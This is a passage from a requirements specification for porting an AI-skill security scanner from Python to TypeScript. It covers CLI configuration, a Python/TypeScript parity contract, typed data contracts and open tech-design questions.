  - When: `scan` runs without `--policy` flag
  - Then: Strict policy is active
- **TC-13.1b: Env var for API key**
  - Given: `SKILL_SCANNER_LLM_API_KEY` set
  - When: `scan --use-llm` runs
  - Then: LLM analyzer uses the provided key

**AC-13.2:** CLI flags override environment variables

- **TC-13.2a: Flag wins over env**
  - Given: `SKILL_SCANNER_POLICY=strict` set and `--policy permissive` passed
  - When: `scan` runs
  - Then: Permissive policy is active

**AC-13.3:** `--policy <preset>` selects a built-in preset

- **TC-13.3a: Preset selection**
  - Given: `--policy strict`
  - When: `scan` runs
  - Then: Strict policy rules apply

**AC-13.4:** `--policy-file <path>` loads a custom YAML policy

- **TC-13.4a: Custom policy loaded**
  - Given: `--policy-file ./my-policy.yaml` with custom overrides
  - When: `scan` runs
  - Then: Custom policy rules apply (merged over defaults)

**AC-13.5:** `--custom-rules <path>` loads additional YARA or signature rules

- **TC-13.5a: Custom rules applied**
  - Given: `--custom-rules ./rules/` containing a custom YARA file
  - When: `scan` runs
  - Then: Custom rules are evaluated alongside built-in rules

**AC-13.6:** Optional analyzers enabled via flags

- **TC-13.6a: Analyzer flags**

  | TC | Flag | Effect |
  |----|------|--------|
  | TC-13.6a-i | `--use-llm` | LLM analyzer enabled |
  | TC-13.6a-ii | `--use-behavioral` | Behavioral analyzer enabled |
  | TC-13.6a-iii | `--use-trigger` | Trigger analyzer enabled |
  | TC-13.6a-iv | `--use-virustotal` | VirusTotal analyzer enabled |

---

### 14. Parity Contract

The TypeScript port matches the Python original's detection behavior. This section defines what "parity" means, what must match exactly, what may differ, and the pass/fail rule.

#### What Must Match

For a given skill and policy preset, the Python and TypeScript versions produce equivalent findings. Equivalence is defined as: the same set of `(ruleId, severity, category, filePath, lineNumber)` tuples, after applying the same policy.

#### Normalization Rules for Comparison

- **Severity values:** Both versions use uppercase (`CRITICAL`, `HIGH`, etc.). No normalization needed.
- **Category values:** Both versions use lowercase snake_case (`prompt_injection`, `command_injection`, etc.). No normalization needed.
- **File paths:** Normalized to relative paths from skill root, forward-slash separators, before comparison. Example: `scripts/run.py`, not `/absolute/path/to/skill/scripts/run.py` or `scripts\run.py`.
- **Null handling:** `null == null` is a match for `filePath` and `lineNumber` (manifest-level findings).
- **Sort order for comparison:** Tuples sorted by `(ruleId, category, filePath ?? "", lineNumber ?? 0)`.

#### Allowed Divergences

- **Metadata fields:** `id` (hash-based, implementation-specific), `snippet` (whitespace/truncation differences), `analyzer` (naming convention differences), `metadata` bag contents
- **Timing:** `scanDurationSeconds` values will differ
- **Error message wording:** Same error types, different prose
- **Field naming convention:** Python uses `snake_case`, TypeScript uses `camelCase`
- **Finding order within a result:** May differ; comparison uses sorted tuples
- **Content-only scanning:** TS-specific capability, not present in Python, not subject to parity validation

#### Pass/Fail Rule

Parity passes when: for every skill in the shared test fixture set, scanned with the same policy preset, the sorted set of `(ruleId, severity, category, filePath, lineNumber)` tuples is identical between Python and TypeScript versions.

#### Acceptance Criteria

**AC-14.1:** Same YARA rules produce same matches on same inputs

- **TC-14.1a: YARA rule parity**
  - Given: The upstream YARA rules and a set of test skill files
  - When: Both Python and TypeScript versions scan the same files
  - Then: Same YARA rule IDs fire on the same files at the same locations

**AC-14.2:** Same signature rules produce same matches on same inputs

- **TC-14.2a: Signature rule parity**
  - Given: The upstream YAML signature rules and a set of test skill files
  - When: Both versions scan the same files
  - Then: Same signature rule IDs match the same content

**AC-14.3:** Same skill scanned with both versions produces equivalent findings

- **TC-14.3a: End-to-end parity on safe skill**
  - Given: The `safe/simple-formatter` test skill and all three policy presets
  - When: Both versions scan with each preset
  - Then: Finding tuples match per preset (should produce zero or equivalent findings)
- **TC-14.3b: End-to-end parity on malicious skill**
  - Given: The `malicious/exfiltrator` test skill and all three policy presets
  - When: Both versions scan with each preset
  - Then: Finding tuples match per preset
- **TC-14.3c: End-to-end parity on prompt injection skill**
  - Given: The `malicious/prompt-injection` test skill and all three policy presets
  - When: Both versions scan with each preset
  - Then: Finding tuples match per preset

**AC-14.4:** Policy presets produce equivalent behavior across both versions

- **TC-14.4a: Preset equivalence**

  | TC | Preset | Expectation |
  |----|--------|-------------|
  | TC-14.4a-i | strict | Same rules fire, same severities |
  | TC-14.4a-ii | balanced | Same rules fire, same severities |
  | TC-14.4a-iii | permissive | Same rules fire, same severities |

**AC-14.5:** Ported test suite passes in TypeScript

- **TC-14.5a: Test parity**
  - Given: Python test suite ported to Vitest
  - When: `vitest run` executes
  - Then: All ported tests pass

---

## Data Contracts

### SDK Input Contracts

```typescript
interface SkillScannerConfig {
  policy?: "strict" | "balanced" | "permissive";
  policyFile?: string;           // path to custom YAML policy
  customRulesDir?: string;       // path to additional YARA/signature rules
  useLlm?: boolean;
  useBehavioral?: boolean;
  useTrigger?: boolean;
  useVirusTotal?: boolean;
  llmProvider?: string;
  llmApiKey?: string;
  llmModel?: string;
  virusTotalApiKey?: string;
}

interface ScanSkillOptions {
  lenient?: boolean;
}

interface ScanDirectoryOptions {
  recursive?: boolean;
  checkOverlap?: boolean;
  lenient?: boolean;
}

interface SkillContent {
  content: string;        // SKILL.md body
  files?: Record<string, string>;  // filename → content map
}
```

`scanSkill` accepts either a filesystem path (string) or a `SkillContent` object. The overload determines whether filesystem-dependent analyzers run.

If the Tech Lead also wants to expose a lower-level API that accepts internal policy objects or custom analyzer instances directly, that's a tech design decision — this contract defines the primary public surface.

### Finding

```typescript
interface Finding {
  id: string;
  ruleId: string;
  category: ThreatCategory;
  severity: Severity;
  title: string;
  description: string;
  filePath: string | null;
  lineNumber: number | null;
  snippet: string | null;
  remediation: string | null;
  analyzer: string | null;
  metadata: Record<string, unknown>;
}
```

### Severity

```typescript
type Severity = "CRITICAL" | "HIGH" | "MEDIUM" | "LOW" | "INFO" | "SAFE";
```

### ThreatCategory

```typescript
type ThreatCategory =
  | "prompt_injection"
  | "command_injection"
  | "data_exfiltration"
  | "unauthorized_tool_use"
  | "obfuscation"
  | "hardcoded_secrets"
  | "social_engineering"
  | "resource_abuse"
  | "policy_violation"
  | "malware"
  | "harmful_content"
  | "skill_discovery_abuse"
  | "transitive_trust_abuse"
  | "autonomy_abuse"
  | "tool_chaining_abuse"
  | "unicode_steganography"
  | "supply_chain_attack";
```

### ScanResult

```typescript
interface ScanResult {
  skillName: string;
  skillDirectory: string | null;   // null for content-only scans
  findings: Finding[];
  scanDurationSeconds: number;
  analyzersUsed: string[];
  analyzersFailed: Array<{ analyzer: string; error: string }>;
  timestamp: string;               // ISO 8601 UTC
  analyzabilityScore: number | null; // 0-100
  analyzabilityDetails: Record<string, unknown>;
  scanMetadata: Record<string, unknown>;
  isSafe: boolean;                 // no CRITICAL or HIGH findings
  maxSeverity: Severity;
}
```

### Report (Multi-Skill)

```typescript
interface Report {
  scanResults: ScanResult[];
  totalSkillsScanned: number;
  totalFindings: number;
  criticalCount: number;
  highCount: number;
  mediumCount: number;
  lowCount: number;
  infoCount: number;
  safeCount: number;
  skillsSkipped: Array<{ skill: string; reason: string }>;
  crossSkillFindings: Finding[];
  timestamp: string;               // ISO 8601 UTC
}
```

Note: `Report` has no aggregate `isSafe` or `maxSeverity` convenience properties, matching the Python version. Consumers compute aggregate safety from per-skill results. A TS-specific ergonomic addition could be considered in tech design.

### Error Types

```typescript
class SkillScannerError extends Error {}
class SkillLoadError extends SkillScannerError {}
class SkillAnalysisError extends SkillScannerError {}
class SkillValidationError extends SkillScannerError {}
class ConfigurationError extends SkillScannerError {}
```

### CLI Exit Codes

**`scan` and `scan-all`:**

| Exit Code | Meaning |
|-----------|---------|
| 0 | Scan completed; no `--fail-on` threshold set, or no findings at or above threshold |
| 1 | Scan completed; findings at or above `--fail-on` threshold |
| 2 | Scan failed (load error, configuration error, etc.) |

Without `--fail-on`, exit code is always 0 regardless of findings. This matches Python's `--fail-on-severity` behavior where the flag is opt-in.

**`validate`:**

| Exit Code | Meaning |
|-----------|---------|
| 0 | Skill structure is valid |
| 1 | Structural issues found |

Validate uses its own exit code semantics independent of scan. No `--fail-on` interaction.

### CLI JSON Output

`--json` output matches the `ScanResult` shape for `scan`, the `Report` shape for `scan-all`, and the `ValidationResult` shape for `validate`. No additional envelope wrapping.

```typescript
interface ValidationResult {
  valid: boolean;
  skillPath: string;
  issues: Array<{ field: string; message: string }>;
}
```

Errors output as:

```typescript
interface CLIError {
  error: string;
  code: "SKILL_LOAD_ERROR" | "ANALYSIS_ERROR" | "VALIDATION_ERROR" | "CONFIG_ERROR";
  details?: string;
}
```

---

## Dependencies

**Upstream source:**
- `cisco-ai-defense/skill-scanner` (cloned into project) — data files, test fixtures, behavioral reference

**Unresolved library dependencies** (see Tech Design Questions):
- YARA engine for Node/Bun (A1)
- AST parser for Python source (A2)
- LLM provider abstraction (A5)

---

## Non-Functional Requirements

### Compatibility
- Bun-primary, Node-compatible
- npm-publishable package with `main` (SDK) and `bin` (CLI) entry points
- Data files (YARA rules, YAML signatures, policy presets) copied from upstream without modification

### Performance
- Single skill static analysis should be comparable to Python version performance (within 2x on equivalent hardware)
- Directory scan parallelizes per-skill scans where possible

### Upstream Tracking
- Data file updates from `cisco-ai-defense/skill-scanner` sync without code changes
- Code changes in upstream are surfaced as PRs for review

---

## Tech Design Questions

1. **YARA backend:** Which YARA implementation works in Node/Bun? Options include yara-wasm, yara-x Node bindings, or a pure-JS YARA evaluator. Must support the upstream `.yar` rule files without modification. This is the highest-risk technical dependency.

2. **AST parsing:** Python uses its own `ast` module for Python source analysis. What TypeScript equivalent parses Python AST? tree-sitter with Python grammar is the likely candidate. Scope of language support for behavioral analysis needs confirmation.

3. **LLM provider abstraction:** Python uses LiteLLM for 100+ providers. What's the TS equivalent? Options: Vercel AI SDK, direct provider SDKs, or a lightweight adapter layer. Core providers required for port acceptance: OpenAI, Anthropic, Ollama. Extended providers (Google, Azure, Bedrock) are validated during abstraction layer selection and added if the chosen layer supports them without additional work.

4. **Archive extraction:** Python uses built-in `zipfile` and `tarfile` with zip bomb detection. What are the TS equivalents that handle safe extraction? Is archive scanning in scope for v1 or deferred?

5. **File magic detection:** Python likely uses `python-magic` or similar. What TS library provides magic number / MIME type detection from file headers?

6. **PDF/Office parsing:** What TS libraries handle PDF JavaScript detection and Office macro detection?

7. **Policy YAML loading:** Python uses PyYAML with deep merge. TS approach — `c12` for config loading with env/file/CLI precedence, or direct YAML parse with custom merge logic?

8. **Test fixture strategy:** The Python test suite uses real skill directories under `evals/test_skills/`. Port these fixtures as-is or reconstruct them? Shared fixture set is needed for parity validation.

9. **Skill internal model:** The internal `Skill` data structure (manifest, file inventory, content) is ported from Python's `models.py`. The policy schema with its 13 subsections is ported from `scan_policy.py`. The Tech Lead defines the TS equivalents as part of the module mapping — these are internal models, not public SDK contracts.
